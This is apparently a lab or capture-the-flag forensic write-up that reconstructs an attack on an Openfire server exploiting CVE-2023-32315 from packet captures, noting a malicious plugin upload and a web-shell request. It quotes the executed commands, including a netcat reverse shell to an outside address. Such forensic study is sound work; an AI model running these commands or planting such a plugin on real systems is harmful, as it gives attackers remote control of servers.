Reconstruct an Openfire server attack timeline by analyzing PCAP files with Wireshark to identify login attempts, plugin uploads, command execution, and the exploited CVE-2023-32315 vulnerability.
## Timeline

Attacker 

![](../../../zimage/Pasted%20image%2020251207164903.png)

![](../../../zimage/Pasted%20image%2020251207164922.png)

- Attacker uploaded a plugin called **openfire-plugin.jar** to the server.

![](../../../zimage/Pasted%20image%2020251207183627.png)

```
POST /plugins/openfire-plugin/cmd.jsp?action=command HTTP/1.1  (application/x-www-form-urlencoded)
```
- "command" parameter:
	- `"command" = "whoami"`
	- `"command" = "nc 192.168.18.160 8888 -e /bin/bash"`
